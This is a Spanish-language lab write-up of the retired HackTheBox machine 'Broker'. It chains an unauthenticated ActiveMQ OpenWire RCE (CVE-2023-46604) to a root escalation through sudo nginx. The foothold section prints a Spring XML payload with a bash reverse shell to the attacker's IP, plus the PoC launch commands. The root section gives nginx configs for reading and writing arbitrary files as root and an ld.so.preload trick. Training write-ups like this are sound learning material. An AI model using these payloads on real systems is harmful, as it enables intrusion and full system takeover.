---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Broker"
formato: máquina
leido: 
aliases:
  - HTB Broker
  - Broker
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-broker

## De qué va

Máquina **Broker** de HackTheBox (Linux, Fácil, retirada). Cadena **servicio → root**: un **Apache ActiveMQ 5.15.15** expuesto cae a **CVE-2023-46604** (RCE no autenticado en el protocolo OpenWire), y el privesc es un **`sudo` sobre `nginx`** que da control total del sistema de archivos a través de una config a medida.

## Cadena en una línea

`nmap` → maraña de puertos de mensajería (1883 MQTT, 5672 AMQP, 61616 OpenWire) → consola ActiveMQ en `:8161` con **default creds `admin:admin`** confirma versión **5.15.15** → **CVE-2023-46604** sobre OpenWire (`:61616`): el server carga un bean XML de Spring remoto que instancia `ProcessBuilder` → reverse shell como `activemq` → `sudo -l`: `NOPASSWD /usr/sbin/nginx` → config nginx que sirve `/` con `autoindex` (lectura) y `dav_methods PUT` (escritura de `authorized_keys`) → `ssh root`.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[Escaneo - identificación de servicio y versión]]
>
> 1. `nmap -p- --min-rate 10000` seguido de `-sCV` sobre los abiertos → 22 (SSH), 80 (nginx, pide auth básica `ActiveMQRealm`), **1883** (MQTT), **5672** (AMQP), **8161** (Jetty, auth básica), **61613/61614/61616**.
> 2. La pila de protocolos de mensajería (MQTT + AMQP + OpenWire + STOMP) es la firma de **ActiveMQ**. El 61616 responde `ActiveMQ ProviderVersion 5.15.15`.

^recon

## Foothold — CVE-2023-46604 (OpenWire RCE)

> **Técnica:** [[MOC - Deserialización]] · [[CVE-2023-46604 - ActiveMQ OpenWire RCE]] · [[Shell - conexión reversa]]
>
> 1. La consola de admin en `http://broker:8161/admin/` abre con **`admin:admin`** y confirma ActiveMQ **5.15.15** → vulnerable a **CVE-2023-46604**.
> 2. El fallo: un paquete OpenWire mal formado hace que el server deserialice una clase `org.springframework.context.support.ClassPathXmlApplicationContext` apuntando a una **URL externa**. El XML de Spring servido por mí instancia un `ProcessBuilder`.
>    ```xml
>    <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
>      <constructor-arg><list>
>        <value>bash</value><value>-c</value>
>        <value>bash -i &gt;&amp; /dev/tcp/10.10.14.x/9001 0&gt;&amp;1</value>
>      </list></constructor-arg>
>    </bean>
>    ```
> 3. Sirvo el XML (`python3 -m http.server 80`), pongo listener (`nc -lnvp 9001`) y lanzo el PoC: `python exploit.py -i <IP> -u http://10.10.14.x/poc-linux.xml`.
> 4. **Confirma:** shell como `activemq` en `/opt/apache-activemq-5.15.15/bin`; `user.txt`.

^foothold

## Root — sudo nginx con config controlada

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sudo - abuso de binario permitido]] · [[Métodos HTTP escribibles - matriz de referencia]]
>
> 1. `sudo -l` → `(ALL : ALL) NOPASSWD: /usr/sbin/nginx`. Poder arrancar nginx como root con una config propia es control total del FS.
> 2. **Lectura arbitraria:** config que corre como `user root`, sirve `root /;` con `autoindex on;` en un puerto alto. `curl localhost:1337/root/root.txt` lee cualquier archivo.
>    ```nginx
>    user root;
>    events { worker_connections 1024; }
>    http { server { listen 1337; root /; autoindex on; } }
>    ```
> 3. **Escritura arbitraria → shell:** la misma config con `dav_methods PUT;` permite subir mi clave pública al `authorized_keys` de root:
>    ```bash
>    sudo /usr/sbin/nginx -c /dev/shm/nginx-write.conf
>    curl -X PUT localhost:1338/root/.ssh/authorized_keys -d 'ssh-ed25519 AAAA...'
>    ```
> 4. **Confirma:** `ssh -i id_ed25519 root@<IP>`.
>
> **Alternativa (`ld.so.preload`):** config con `error_log /etc/ld.so.preload warn;`; una petición a un `.so` inexistente escribe su ruta en `ld.so.preload`; un `.so` malicioso (`constructor` que hace `chmod u+s /bin/bash`) se carga en el próximo binario → `bash -p`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - Deserialización]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-broker`)
- [ ] Candidato a zettel: **CVE-2023-46604** — ActiveMQ OpenWire carga un `ClassPathXmlApplicationContext` desde URL remota → RCE no autenticado. Enlace naranja arriba.
- [ ] Candidato a zettel: **sudo sobre un binario que acepta config/archivo propio** (nginx, pero el patrón es general: `tcpdump -z`, `apache2 -f`, cualquier servicio que corra como root con config controlada). Hoy no hay nota de abuso de sudo por binario permitido.

## Notas

El patrón transferible no es el CVE sino el privesc: **cuando `sudo` te deja correr un daemon con una config a tu gusto, tenés lectura y escritura como root sin exploit**. nginx lo hace con `autoindex`/`dav PUT`; el truco de `error_log → ld.so.preload` generaliza a cualquier binario que escriba un log a una ruta que elijas.
